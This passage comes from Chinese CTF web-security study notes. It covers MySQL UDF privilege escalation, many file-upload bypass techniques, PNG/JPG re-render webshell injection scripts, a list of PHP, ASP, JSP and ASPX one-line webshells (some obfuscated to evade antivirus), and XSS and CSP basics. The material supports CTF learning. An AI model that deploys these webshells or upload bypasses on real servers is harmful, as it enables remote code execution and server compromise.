        $stmt = $conn->prepare("SELECT * FROM users WHERE username = :name AND password = :passwd");
        $stmt->bindParam(':name', $name);
        $stmt->bindParam(':passwd', $passwd);
        $exe = $stmt->execute();
        if (!$exe){
            die('error');
        }
        $result = $stmt->fetchAll();
        if (!empty($result)) {
            echo '登录成功！';
        } else {
            echo "用户名或密码错误";
        }
    }
}catch(PDOException $e){
    die('connect error:'.$e->getMessage());
}
$conn = null;
?>
```

**一般什么时候无法进行预编译？**

预编译一般在作用在可参数化的SQL语句

如果是对于不可参数化的位置，则无法进行预编译，因为预编译只能绑定“值”，不能绑定表名、字段名、库名、别名，类似开发场景一般是：

- 动态排序
- 多租户按表分表
- 动态选择查询字段
- 报表系统自定义维度

比如说对于

```sql
SELECT * FROM users ORDER BY ?
```

其中 ? 是可以被传递过来的参数，例如 id，但如果是 `id;drop table users --`，就会被注入，因为这个位置是不可以被参数化的

另一种情况是如果 SQL 语句是动态生成的，比如说场景是可以多选的筛选/批量查找/批量删除，就会出现条件数量不固定/参数数量不固定的情况，那么这也是不能预编译的

### UDF提权

**UDF（User Defined Function，用户自定义函数）**是MySQL提供的一个功能，可以通过编写DLL扩展为MySQL添加新函数，扩充其功能

当获得MySQL权限之后，即可通过这种方式上传自定义的扩展文件，从MySQL中执行系统命令

不过这个利用条件比较苛刻：你需要获得一个MySQL的账号，然后拥有 insert 和 delete 的权限，有文件导入导出权限

为什么不直接写一个 Webshell 进去？一个是服务器可能会禁用相关函数，第二个是可能无法在Web目录中写入文件，但是UDF写入的 `.dll` / `.so` 文件，第三个权限问题，浏览器写马进去的一般都是 `www-data`，但是 MySQL 一般都是以 root 权限启动的，所以提权完一般也都会获得 root 权限

有个UDF文件大全： <https://github.com/SafeGroceryStore/MDUT/tree/main/MDAT-DEV/src/main/Plugins/Mysql>

有个例题：[BUUCTF在线评测](https://buuoj.cn/challenges#[Mysql]CVE-2012-2122)

连接成功后，可以先查看 `secure_file_priv`

`secure_file_priv` 是用来限制 `load dumpfile`、`into/outfile`、`load_file()` 函数在哪个目录下拥有上传或者读取文件的权限，可以看到这里为空，也就是没有限制；

- 当 `secure_file_priv` 的值为 `null` ，表示限制 mysqld 不允许导入 | 导出，此时无法提权；
- 当 `secure_file_priv` 的值为 `/tmp/` ，表示限制 mysqld 的导入 | 导出只能发生在 /tmp/ 目录下，此时也无法提权；
- 当 `secure_file_priv` 的值没有具体值时，表示不对 mysqld 的导入 | 导出做限制，此时可提权

```bash
mysql> show variables like "%secure_file_priv%";

+------------------+-------+
| Variable_name    | Value |
+------------------+-------+
| secure_file_priv |       |
+------------------+-------+
```

然后得需要知道导入导出的路径，也就是 `plugin` 的路径：

```bash
select @@plugin_dir;
show variables like 'plugin%';

mysql> select @@plugin_dir;

+------------------------------+
| @@plugin_dir                 |
+------------------------------+
| /usr/local/mysql/lib/plugin/ |
+------------------------------+

mysql> show variables like 'plugin%';

+---------------+------------------------------+
| Variable_name | Value                        |
+---------------+------------------------------+
| plugin_dir    | /usr/local/mysql/lib/plugin/ |
+---------------+------------------------------+
```

知道了路径之后，可以查看系统信息：

```bash
mysql> show variables like 'version_compile_%';

+-------------------------+--------+
| Variable_name           | Value  |
+-------------------------+--------+
| version_compile_machine | x86_64 |
| version_compile_os      | Linux  |
+-------------------------+--------+
```

判断完系统之后，可以直接下载对应的UDF文件，然后解码并写入：

```bash
mysql> select unhex("7F454C46020101...") into dumpfile "/usr/local/mysql/lib/plugin/9527.so";
```

然后可以使用 `sys_eval` 函数来执行系统命令，先创建这个函数：

```bash
mysql> create function sys_eval returns string soname "9527.so";
```

也可以用：

```
-- 1. 带回显
CREATE FUNCTION sys_eval RETURNS STRING SONAME '9527.so';

-- 2. 无回显
CREATE FUNCTION sys_exec RETURNS INT SONAME '9527.so';

-- 3. 二进制/加密命令执行，绕过WAF/过滤
CREATE FUNCTION sys_bineval RETURNS STRING SONAME '9527.so';
```

成功创建后，使用这个命令：

```
mysql> select sys_eval("ls /");

| sys_eval("ls")   |
|0x626...
```

将十六进制转换回来，就能看到根目录，之后就是自己寻找的环节了

---

## 文件上传

[CTF show 文件上传篇（web151-170，看这一篇就够啦）-CSDN博客](https://blog.csdn.net/qq_65165505/article/details/141370798#:~:text=在我们上传文件后，网站会对图片进行二次处理（格式、尺寸要求等），服务器会把里面的内容进行替换更新，处理完成后，根据我们原有的图片生成一个新的图片并放到网站对应的标签进行显示。,将一个正常显示的图片，上传到服务器。 寻找图片被渲染后与原始图片部分对比仍然相同的数据块部分，将Webshell代码插在该部分，然后上传。)

[【WEB】文件上传 | 狼组安全团队公开知识库](https://wiki.wgpsec.org/knowledge/ctf/uploadfile.html)

利用服务端代码对文件上传路径变量过滤不严格将可执行的文件上传到一个到服务器中 ，再通过URL去访问以执行恶意代码

### 普通php/phtml文件上传

直接上传一句话木马：

```js
GIF89a
<script language="php">eval($_POST['a']);</script>
```

或者

```
<?php
@eval ($_POST['a']);
?>
```

然后直接带着URL+上传文件路径直接访问，然后蚁剑连接，密码就是a

### 抓包更改后缀

**服务端检测（MINE类型检测）**

> MIME (Multipurpose Internet Mail Extensions) 是描述消息内容类型的因特网标准。

服务器代码判断$_FILES `[”file“]["type"]` 是不是图片格式（`image/jpeg`、`image/png`、`image/gif`），如果不是，则不允许上传

这种类型的题目可以直接BP拦截然后将该文件Content-Type改成他接受的格式即可

### %00截断

如果发现上传文件源码是直接拼接一个后缀上去，例如 `<file_name>.'.jpg'`，或者只是对目标路径进行检测，看是否含 jpg 之类的，可以考虑 `%00` 截断（要是看不了源码也可以尝试截断）

`00`代表结算符，能把后面的其他东西都删除，从而达到一个上传php文件的效果

（截断条件：PHP版本小于5.3.4，PHP的magic_quotes_gpc为OFF状态）

例如上传文件shell.php，上传文件路径为/?upload=shell.php

```
/?upload=shell.php%00.jpg -> /?upload=shell.php

/111.php%00.gif/111.gif -> /111.php
```

### 通过.htaccess或者user.ini进行文件上传

**.htaccess文件**或者称为**分布式配置文件**，它是 Apache 服务器中的配置文件，提供了针对每个目录设置不同的配置的方法。有些服务器在上传认证时没有拦截.htaccess文件上传，就会造成恶意用户利用上传 .htaccess 文件解析漏洞，来绕过验证进行上传WEBShell

文件内容：

```
<FilesMatch "a.jpg">
SetHandler application/x-httpd-php
</FilesMatch>
```

这样你上传了a.jpg的文件，他会把此文件当作php解析

**.user.ini** 是一个 PHP 专用的 **目录级配置文件**，自 PHP 5.3.0 引入，仅作用于 **当前目录及其所有子目录**（CGI/FastCGI 模式下生效）。它的工作方式类似 Apache 的 **.htaccess**，但只针对 PHP 解释器，不影响 Web 服务器本身。用户可以通过 `.user.ini` 文件来设置特定目录和子目录下的 PHP 配置。这些设置会覆盖全局 `php.ini` 的相应配置

文件内容：

```
auto_prepend_file=shell.png
```

在访问主页文件时，会自动包含shell.png文件，将其文件内容当在php代码执行

步骤：先上传 `.user.ini` 文件，再上传shell.png，成功之后蚁剑连接，但注意URL不要带上shell.png，因为会自动包含进去

### 解析漏洞

主要有目录解析、文件解析，Apache解析漏洞、Nginx解析漏洞、IIS7.5解析漏洞

#### 目录解析

服务器会把 `.asp` 和 `.asp`目录下的文件都解析成asp文件

```
www.xxx.com/xxx.asp/xxx.jpg
```

#### 文件解析

服务器默认不解析`;`后面的内容，因此`xxx.asp;jpg`被解析为`xxx.asp`文件了

```
www.xxx.com/xxx.asp;.jpg
```

#### Apache解析漏洞

服务器代码中限制了某些后缀的文件不允许上传，但是有些Apache是允许解析其它后缀的，例如在httpd.conf中如果配置有如下代码，则能够解析php和phtml文件

```
AddType application/x-httpd-php .php .phtml
```

常用后缀：`*.php` `*.php3` `*.php4` `*.php5` `*.phtml` `*.pht`

它可以通过mod_php来运行PHP网页，在解析PHP时，**1.php\x0A** (**1.php%0A**) 将被按照PHP后缀进行解析

```php
<FilesMatch \.php$>
	SetHandler application/x-httpd-php
</FilesMatch>

DirectoryIndex disabled
DirectoryIndex index.php index.html

<Directory /var/www>
	Options -Indexes
	AllowOverride ALL
</Directory>
```

Apache默认一个文件可以有多个用.分割得后缀，当最右边的后缀无法识别（mime.types文件中的为合法后缀）则继续向左看，直到碰到合法后缀才进行解析（以最后一个合法后缀为准）,可用来绕过黑名单过滤

#### Nginx解析漏洞

与Nginx、php版本无关，属于用户配置不当造成的解析漏洞

**cgi.fix_pathinfo**

该位于配置文件php.ini中，默认开启

当php遇到文件路径 `/test.png/x.php` 时，若 `/test.png/x.php` 不存在，则会去掉最后的 `/x.php`，然后判断 `/test.png`

是否存在，若存在，则把 `/test.png`当做文件`/test.png/x.php` 解析，如若 `test.png` 还不存在如果在其前面还有后缀，继续前面的步骤，以此类推。若是关闭该选项，访问 `/test.jpg/x.php` 只会返回找不到文件

```
www.xxxx.com/UploadFiles/image/1.jpg/1.php
www.xxxx.com/UploadFiles/image/1.jpg%00.php www.xxxx.com/UploadFiles/image/1.jpg/%20\0.php
```

#### IIS7.5解析漏洞

与Nginx类似

### 竞争条件攻击

一些网站上传文件的逻辑时先允许上传任意文件，然后检查上传文件的文件是否包含WebShell脚本，如果包含则删除该文件。这里存在的问题是文件上传成功后和删除文件之间存在一个短暂的时间差（因为需要执行检查文件和删除文件的操作），攻击者可以利用这个时间差完成竞争条件的上传漏洞攻击

先上传一个WebShell脚本1.php，1.php的内容为生成一个新的WebShell脚本shell.php，1.php写入如下代码

```php
<?php
	fputs(fopen("../shell.php", "w"),'<?php @eval($_POST['cmd']); ?>');
?>
```

当1.php上传完成后，客立即访问1.php，会在服务端当前目录下自动生成shell.php，这时就利用了时间差完成了WebShell的上传

### 双文件上传

适用于只对第一个上传的文件进行过滤，而对后面的文件不做过滤操作

本地POST上传文件：

```html
<form action="https://www.xxx.com/xxx.asp(php)" method="post"
name="form1" enctype="multipart/form‐data">
<input name="FileName1" type="FILE" class="tx1" size="40">
<input name="FileName2" type="FILE" class="tx1" size="40">
<input type="submit" name="Submit" value="上传">
</form>
```

然后第一个上传的文件是允许类型，第二个文件上传php等即可

### ZIP压缩包传马

直接将一句话木马写入压缩包即可（用文本编辑器写入）

### 图片马

创建一个a.php文件

```php
<?php phpinfo(); ?>
```

然后在cmd.exe里，将gif文件和php文件合成为新的一张（ /b：二进制、 /a：追加 ）

```bash
copy b.gif /b + a.php /a w.gif
```

![](./images/21.webp)

然后用NotePad++打开，就能发现被成功拼接了

![](./images/22.webp)

上传图片马：

将2.jpg上传至服务器（如/upload/2.jpg）

构造URL：`http://127.0.0.1/include.php?file=upload/2.jpg`

服务器解析2.jpg时执行隐藏的PHP代码。

使用蚁剑连接

### 二次渲染

适用于对于上传的文件，有些网站会对图片进行二次处理（格式、尺寸等），服务器会把里面的内容进行替换更新，处理完成后，根据原有图片生成新的进行显示

（下载网站显示的图片，看看某些属性是否进行了变更）

类似环境源码：

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])){
    // 获得上传文件的基本信息，文件名，类型，大小，临时文件路径
    $filename = $_FILES['upload_file']['name'];
    $filetype = $_FILES['upload_file']['type'];
    $tmpname = $_FILES['upload_file']['tmp_name'];

    $target_path=UPLOAD_PATH.basename($filename);

    // 获得上传文件的扩展名
    $fileext= substr(strrchr($filename,"."),1);

    //判断文件后缀与类型，合法才进行上传操作
    if(($fileext == "jpg") && ($filetype=="image/jpeg")){
        if(move_uploaded_file($tmpname,$target_path))
        {
            //使用上传的图片生成新的图片
            $im = imagecreatefromjpeg($target_path);

            if($im == false){
                $msg = "该文件不是jpg格式的图片！";
                @unlink($target_path);
            }else{
                //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".jpg";
                $newimagepath = UPLOAD_PATH.$newfilename;
                imagejpeg($im,$newimagepath);
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.$newfilename;
                @unlink($target_path);
                $is_upload = true;
            }
        } else {
            $msg = "上传出错！";
        }

    }else if(($fileext == "png") && ($filetype=="image/png")){
        if(move_uploaded_file($tmpname,$target_path))
        {
            //使用上传的图片生成新的图片
            $im = imagecreatefrompng($target_path);

            if($im == false){
                $msg = "该文件不是png格式的图片！";
                @unlink($target_path);
            }else{
                 //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".png";
                $newimagepath = UPLOAD_PATH.$newfilename;
                imagepng($im,$newimagepath);
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.$newfilename;
                @unlink($target_path);
                $is_upload = true;
            }
        } else {
            $msg = "上传出错！";
        }

    }else if(($fileext == "gif") && ($filetype=="image/gif")){
        if(move_uploaded_file($tmpname,$target_path))
        {
            //使用上传的图片生成新的图片
            $im = imagecreatefromgif($target_path);
            if($im == false){
                $msg = "该文件不是gif格式的图片！";
                @unlink($target_path);
            }else{
                //给新图片指定文件名
                srand(time());
                $newfilename = strval(rand()).".gif";
                $newimagepath = UPLOAD_PATH.$newfilename;
                imagegif($im,$newimagepath);
                //显示二次渲染后的图片（使用用户上传图片生成的新图片）
                $img_path = UPLOAD_PATH.$newfilename;
                @unlink($target_path);
                $is_upload = true;
            }
        } else {
            $msg = "上传出错！";
        }
    }else{
        $msg = "只允许上传后缀为.jpg|.png|.gif的图片文件！";
    }
}
```

#### GIF二次渲染

`GIF` 绕过二次渲染的方法，就是通过对比上传前和上传后的两个文件，如果说哪个位置，它的上传前和上传后的没有变，我们就把php一句话代码插入到这个位置（用010Editor查看）

![](./images/23.webp)

（图片来源：[【文件上传绕过】——二次渲染漏洞_二次渲染绕过-CSDN博客](https://blog.csdn.net/weixin_45588247/article/details/119177948)）

#### PNG二次渲染

PNG定义了两种类型的数据块，一种是称为关键数据块，这是标准的数据块，另一种叫做辅助数据块，这是可选的数据块，关键数据块定义了3个标准数据块( **IHDR** , **IDAT** , **IEND** )，每个PNG文件都必须包含它们

**IDAT：**

> `图像数据块IDAT(image data chunk)`：它存储`实际的数据`，在数据流中可包含`多个连续顺序的图像数据块`
> `IDAT`存放着图像真正的数据信息

所以我们下面用php脚本向IDAT数据块中写入一句话木马：

```php
<?php
  $p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
             0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
             0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
             0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
             0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
             0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
             0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
             0x66, 0x44, 0x50, 0x33);

$img = imagecreatetruecolor(32, 32);

for ($y = 0; $y < sizeof($p); $y += 3) {
  $r = $p[$y];
  $g = $p[$y+1];
  $b = $p[$y+2];
  $color = imagecolorallocate($img, $r, $g, $b);
  imagesetpixel($img, round($y / 3), 0, $color);
}

imagepng($img,'./1.png');
?>
```

运行后生成1.png，然后NotePad++打开后能看到一句话木马

#### JPG二次渲染

脚本：（若生成失败，就多选取几张进行尝试）

```php
<?php
    /*

    The algorithm of injecting the payload into the JPG image, which will keep unchanged after transformations caused by PHP functions imagecopyresized() and imagecopyresampled().
    It is necessary that the size and quality of the initial image are the same as those of the processed image.

    1) Upload an arbitrary image via secured files upload script
    2) Save the processed image and launch:
    jpg_payload.php <jpg_name.jpg>

    In case of successful injection you will get a specially crafted image, which should be uploaded again.

    Since the most straightforward injection method is used, the following problems can occur:
    1) After the second processing the injected data may become partially corrupted.
    2) The jpg_payload.php script outputs "Something's wrong".
    If this happens, try to change the payload (e.g. add some symbols at the beginning) or try another initial image.

    Sergey Bobrov @Black2Fan.

    See also:
    https://www.idontplaydarts.com/2012/06/encoding-web-shells-in-png-idat-chunks/

    */

    $miniPayload = "<?=phpinfo();?>";

    if(!extension_loaded('gd') || !function_exists('imagecreatefromjpeg')) {
        die('php-gd is not installed');
    }

    if(!isset($argv[1])) {
        die('php jpg_payload.php <jpg_name.jpg>');
    }

    set_error_handler("custom_error_handler");

    for($pad = 0; $pad < 1024; $pad++) {
        $nullbytePayloadSize = $pad;
        $dis = new DataInputStream($argv[1]);
        $outStream = file_get_contents($argv[1]);
        $extraBytes = 0;
        $correctImage = TRUE;

        if($dis->readShort() != 0xFFD8) {
            die('Incorrect SOI marker');
        }

        while((!$dis->eof()) && ($dis->readByte() == 0xFF)) {
            $marker = $dis->readByte();
            $size = $dis->readShort() - 2;
            $dis->skip($size);
            if($marker === 0xDA) {
                $startPos = $dis->seek();
                $outStreamTmp =
                    substr($outStream, 0, $startPos) .
                    $miniPayload .
                    str_repeat("\0",$nullbytePayloadSize) .
                    substr($outStream, $startPos);
                checkImage('_'.$argv[1], $outStreamTmp, TRUE);
                if($extraBytes !== 0) {
                    while((!$dis->eof())) {
                        if($dis->readByte() === 0xFF) {
                            if($dis->readByte !== 0x00) {
                                break;
                            }
                        }
                    }
                    $stopPos = $dis->seek() - 2;
                    $imageStreamSize = $stopPos - $startPos;
                    $outStream =
                        substr($outStream, 0, $startPos) .
                        $miniPayload .
                        substr(
                            str_repeat("\0",$nullbytePayloadSize).
                                substr($outStream, $startPos, $imageStreamSize),
                            0,
                            $nullbytePayloadSize+$imageStreamSize-$extraBytes) .
                                substr($outStream, $stopPos);
                } elseif($correctImage) {
                    $outStream = $outStreamTmp;
                } else {
                    break;
                }
                if(checkImage('payload_'.$argv[1], $outStream)) {
                    die('Success!');
                } else {
                    break;
                }
            }
        }
    }
    unlink('payload_'.$argv[1]);
    die('Something\'s wrong');

    function checkImage($filename, $data, $unlink = FALSE) {
        global $correctImage;
        file_put_contents($filename, $data);
        $correctImage = TRUE;
        imagecreatefromjpeg($filename);
        if($unlink)
            unlink($filename);
        return $correctImage;
    }

    function custom_error_handler($errno, $errstr, $errfile, $errline) {
        global $extraBytes, $correctImage;
        $correctImage = FALSE;
        if(preg_match('/(\d+) extraneous bytes before marker/', $errstr, $m)) {
            if(isset($m[1])) {
                $extraBytes = (int)$m[1];
            }
        }
    }

    class DataInputStream {
        private $binData;
        private $order;
        private $size;

        public function __construct($filename, $order = false, $fromString = false) {
            $this->binData = '';
            $this->order = $order;
            if(!$fromString) {
                if(!file_exists($filename) || !is_file($filename))
                    die('File not exists ['.$filename.']');
                $this->binData = file_get_contents($filename);
            } else {
                $this->binData = $filename;
            }
            $this->size = strlen($this->binData);
        }

        public function seek() {
            return ($this->size - strlen($this->binData));
        }

        public function skip($skip) {
            $this->binData = substr($this->binData, $skip);
        }

        public function readByte() {
            if($this->eof()) {
                die('End Of File');
            }
            $byte = substr($this->binData, 0, 1);
            $this->binData = substr($this->binData, 1);
            return ord($byte);
        }

        public function readShort() {
            if(strlen($this->binData) < 2) {
                die('End Of File');
            }
            $short = substr($this->binData, 0, 2);
            $this->binData = substr($this->binData, 2);
            if($this->order) {
                $short = (ord($short[1]) << 8) + ord($short[0]);
            } else {
                $short = (ord($short[0]) << 8) + ord($short[1]);
            }
            return $short;
        }

        public function eof() {
            return !$this->binData||(strlen($this->binData) === 0);
        }
    }
?>
```

输入下面命令生成JPG图片马

```bash
php jpg_payload.php a.jpg
```

### 通过文件名传马

这个算是个特殊情况，也就是直接将你的文件名直接输出在页面上，这个时候你可以直接将文件名改成一句话木马，比如：

```php
<?=@system($_GET[2]);?>.phtml
<?=@system($_GET[2]);?>.php
```

这样当他输出文件名的时候就直接当js代码嵌入进网页了，然后可以直接GET传参

### 常用一句话木马

简一句话木马

```
<?php @eval($_POST['cmd']);?>
```

绕过`<?`限制的一句话木马

```js
<script language = 'php'>@eval($_POST[cmd]);</script>
```

绕过`<?php ?>`限制的一句话木马

```php
<?= @eval($_POST['cmd']);
```

asp一句话木马

```
<%eval(Request.Item["cmd"],”unsafe”);%>
```

JSP一句话木马

```jsp
<%if(request.getParameter("f")!=null)(newjava.io.FileOutputStream (application.getRealPath("\\")+request.getParameter("f"))).write (request.getParameter("t").getBytes());%>
```

JSP一句话免杀（ASCLL编码）

```jsp
<%@ page contentType="text/html;charset=UTF-8"  language="java" %>
<%
    if(request.getParameter("cmd")!=null){
        Class rt = Class.forName(new String(new byte[] { 106, 97, 118, 97, 46, 108, 97, 110, 103, 46, 82, 117, 110, 116, 105, 109, 101 }));
        Process e = (Process) rt.getMethod(new String(new byte[] { 101, 120, 101, 99 }), String.class).invoke(rt.getMethod(new String(new byte[] { 103, 101, 116, 82, 117, 110, 116, 105, 109, 101 })).invoke(null), request.getParameter("cmd") );
        java.io.InputStream in = e.getInputStream();
        int a = -1;byte[] b = new byte[2048];out.print("<pre>");
        while((a=in.read(b))!=-1){ out.println(new String(b)); }out.print("</pre>");
    }
%>
```

ASPX一句话

```
<script language="C#"runat="server">WebAdmin2Y.x.y a=new WebAdmin2Y.x.y("add6bb58e139be10")</script>
```

### 例题

**[攻防世界](https://adworld.xctf.org.cn/challenges/list) easyupload**

简简单单上传php用蚁剑连接即可

---

**[UUCTF 2022 新生赛]ez_upload | NSSCTF](https://www.nssctf.cn/problem/3094)**

这题后端代码校验，匹配第一个`.`知道末尾，用 `1.jpg.php`即可绕过

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]Upload again!) 运用.htaccess**

上传.htaccess后再上传规定文件，再连蚁剑

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#[SUCTF 2018]GetShell) GetShell**

```php
if($contents=file_get_contents($_FILES["file"]["tmp_name"])){
    $data=substr($contents,5);
    foreach ($black_char as $b) {
        if (stripos($data, $b) !== false){
            die("illegal char");
        }
    }
}
```

不含字母和数字的文件上传

```php
<?=$_=[];$__=$_.$_;$_=($_==$__);$__=($_==$_);$___=~区[$__].~冈[$__].~区[$__].~勺[$__].~皮[$__].~针[$__];$____=~码[$__].~寸[$__].~小[$__].~欠[$__].~立[$__];$___($$____[_]);
```

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#[CISCN2019 总决赛 Day2 Web1]Easyweb) EasyWeb**

结合了SQL和文件上传，这里是个用文件名写马

---

## XXS

（好像现在越来越常见了）（结合CSRF进行攻击）

[XSS跨站脚本攻击详解（包括攻击方式和防御方式）-阿里云开发者社区](https://developer.aliyun.com/article/1611465)

[【Web安全】XSS攻击与绕过_输入框xss攻击-CSDN博客](https://blog.csdn.net/likinguuu/article/details/136530759)

[XSS跨站脚本攻击详解 - 宇星海 - 博客园](https://www.cnblogs.com/Yu-Xing-Hai/p/18597430/XSS)

**XSS(Cross Site Scripting)**，通常指的是通过利用网页开发时留下的漏洞，通过巧妙的方法注入恶意指令代码到网页，使用户加载并执行攻击者恶意制造的网页程序。这些恶意网页程序通常是JavaScript，但实际上也可以包括Java、 VBScript、ActiveX、 Flash 或者甚至是普通的HTML。攻击成功后，攻击者可能得到包括但不限于更高的权限（如执行一些操作）、私密网页内容、会话和cookie等各种内容

最常见的就是

```js
<script>alert(1)</script>
```

会在网页上弹出一个1

HTML是一种超文本标记语言，通过将一些字符特殊地对待来区别文本和标记，例如，小于符号（<）被看作是HTML标签的开始，与之间的字符是页面的标题等等

当动态页面中插入的内容含有这些特殊字符（如<）时，用户浏览器会将其误认为是插入了HTML标签，当这些HTML标签引入了一段JavaScript脚本时，这些脚本程序就将会在用户浏览器中执行

### 存储型

![](./images/24.webp)

### 反射型

![](./images/24.webp)

### DOM型

DOM型XSS攻击（Document Object Model Cross-Site Scripting）是一种特殊的XSS攻击，其原理是利用客户端浏览器对DOM（文档对象模型）的操作进行攻击。与传统的XSS攻击不同，DOM型XSS攻击不需要服务器端的参与，而是完全在客户端执行

DOM型XSS攻击的主要原理是攻击者通过构造恶意URL，向目标网页传递参数，然后在客户端浏览器中执行恶意脚本。当目标网页的JavaScript代码解析URL参数并将其插入到DOM中时，如果没有对参数进行适当的过滤和处理，就可能导致恶意脚本的执行

看以下代码：

```html
<html>
    <head>
        <title>DOM Based XSS Demo</title>
        <script>
        function xsstest() {

        var str = document.getElementById("input").value;
        document.getElementById("output").innerHTML = "<img
        src='"+str+"'></img>";
        }
        </script>
    </head>
    <body>
    <div id="output"></div>
    <input type="text" id="input" size=50 value="" />
    <input type="button" value="submit" onclick="xsstest()" />
    </body>
</html>
```

submit按钮的onclick事件调用了xsstest()函数。而在xsstest()中，修改了页面的DOM节点，通过innerHTML把一段用户数据当作HTML写入到页面中，造成了DOM Based XSS

### 同源策略

同源策略限制了不同源之间如何进行资源交互，是用于隔离潜在恶意文件的重要安全机制。 是否同源由URL决定，URL由协议、域名、端口和路径组成，如果两个URL的协议、域名和端口相同，则表示他们同源。

**file域的同源策略**

在之前的浏览器中，任意两个file域的URI被认为是同源的。本地磁盘上的任何HTML文件都可以读取本地磁盘上的任何其他文件。

从Gecko 1.9开始，文件使用了更细致的同源策略，只有当源文件的父目录是目标文件的祖先目录时，文件才能读取另一个文件。

**cookie的同源策略**

cookie使用不同的源定义方式，一个页面可以为本域和任何父域设置cookie，只要是父域不是公共后缀(public suffix)即可。

不管使用哪个协议(HTTP/HTTPS)或端口号，浏览器都允许给定的域以及其任何子域名访问cookie。设置 cookie时，可以使用 `domain` / `path` / `secure` 和 `http-only` 标记来限定其访问性。

所以 `https://localhost:8080/` 和 `http://localhost:8081/` 的Cookie是共享的。

**源的更改**

同源策略认为域和子域属于不同的域，例如 `child1.a.com` 与 `a.com` / `child1.a.com` 与 `child2.a.com` / `xxx.child1.a.com` 与 `child1.a.com` 两两不同源。

对于这种情况，可以在两个方面各自设置 ``` document.domain='``a.com``' ``` 来改变其源来实现以上任意两个页面之间的通信。

另外因为浏览器单独保存端口号，这种赋值会导致端口号被重写为 `null` 。

**跨源访问**

同源策略控制了不同源之间的交互，这些交互通常分为三类：

- **通常允许跨域写操作(Cross-origin writes)**
  - 链接(links)
  - 重定向
  - 表单提交
- 通常允许跨域资源嵌入(Cross-origin embedding)
- 通常不允许跨域读操作(Cross-origin reads)

可能嵌入跨源的资源的一些示例有：

- `<script src="..."></script>` 标签嵌入跨域脚本。语法错误信息只能在同源脚本中捕捉到。
- `<link rel="stylesheet" href="...">` 标签嵌入CSS。由于CSS的松散的语法规则，CSS的跨域需要一个设置正确的Content-Type 消息头。
- `<img>` / `<video>` / `<audio>` 嵌入多媒体资源。
- `<object>` `<embed>` 和 `<applet>` 的插件。
- `@font-face` 引入的字体。一些浏览器允许跨域字体( cross-origin fonts)，一些需要同源字体(same-origin fonts)。
- `<frame>` 和 `<iframe>` 载入的任何资源。站点可以使用X-Frame-Options消息头来阻止这种形式的跨域交互。

**JSONP跨域**

JSONP就是利用 `<script>` 标签的跨域能力实现跨域数据的访问，请求动态生成的JavaScript脚本同时带一个callback函数名作为参数。

服务端收到请求后，动态生成脚本产生数据，并在代码中以产生的数据为参数调用callback函数。

JSONP也存在一些安全问题，例如当对传入/传回参数没有做校验就直接执行返回的时候，会造成XSS问题。没有做Referer或Token校验就给出数据的时候，可能会造成数据泄露。

另外JSONP在没有设置callback函数的白名单情况下，可以合法的做一些设计之外的函数调用，引入问题。这种攻击也被称为SOME攻击。

**跨源脚本API访问**

Javascript的APIs中，如 `iframe.contentWindow` , `window.parent`, `window.open` 和 `window.opener` 允许文档间相互引用。当两个文档的源不同时，这些引用方式将对 `window` 和 `location` 对象的访问添加限制。

**跨源数据存储访问**

存储在浏览器中的数据，如 `localStorage` 和 `IndexedDB`，以源进行分割。每个源都拥有自己单独的存储空间，一个源中的Javascript脚本不能对属于其它源的数据进行读写操作。

### CSP

#### 原理

**CSP**，全名为 **Content Security Policy**，意思就是你可以为自己的网页制定一些规范，告诉浏览器我的网页只允许符合这个规则的內容，不符合的都帮我挡掉

来看个示例：

```html
<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="script-src 'none'">
</head>
<body>
  <script>alert(1)</script>
  CSP test
</body>
</html>
```

这个例子中，由于设置了 `content="script-src 'none'` 所以这个网页不会允许任何一个 Script 代码执行

但是这个 `script-src` 是个泛指

假设页面上有 `<a href="javascript:alert(1)">click</a>`，这一段 HTML 没有 script 标签也没有 src，点下去之后依然会被 CSP 阻挡并出现错误消息，因为 `script-src 'none'` 的意思就是：「阻止任何 JavaScript 的执行」，无论是用 script 标签、event handler 还是可以 javascript: 假协议，结果都是一样的

基本上常见的规则有以下几种：

1. `*`，允许除了 `data:` 跟 `blob:` 还有 `filesystem:` 以外的所有 URL
2. `'none'`，什么都不允许
3. `'self'`，只允许 same-origin 的资源
4. `https:`，允许所有 HTTPS 的资源
5. `example.com`，允许特定 domain（HTTP 跟 HTTPS 都可以）
6. `https://example.com`，允许特定 origin（只允许 HTTPS）

例如说 `script-src *` 基本上跟没设置差不多，而 `script-src 'none'` 直接不允许你执行任何的 JavaScript

另外，有些规则是可以叠加的，以实务上来说很常会看见这样的规则：

```
script-src 'self' cdn.example.com www.google-analytics.com *.facebook.net
```

通过 CSP，我们可以告诉浏览器哪些资源允许加载，哪些不允许加载

具体内容可以看下面这个：

[XSS 的第三道防線：降低影響範圍 | Beyond XSS](https://aszx87410.github.io/beyond-xss/ch2/xss-defense-csp/)

#### CSPbypass

##### 不安全的domain

小明看完看了一下自己的项目，发现 JavaScript 的档案都来自于 `https://unpkg.com` 上的套件，因此加上了如下的 CSP，请问 `script-src` 的部分有什么问题？

```
Content-Security-Policy: script-src https://unpkg.com;
```

`https://unpkg.com` 是一个**公开的 CDN**，任何人都可以：发布 npm 包 → 自动在 unpkg 上可访问，利用供应链攻击修改现有包，再或者是上传专门用于绕过 CSP 的恶意库

当 CSP 只写 `script-src https://unpkg.com;` 时，等于允许执行该域名下的任意 JavaScript 文件

所以你需要写完整路径：`https://unpkg.com/react@16.7.0/`

##### base绕过

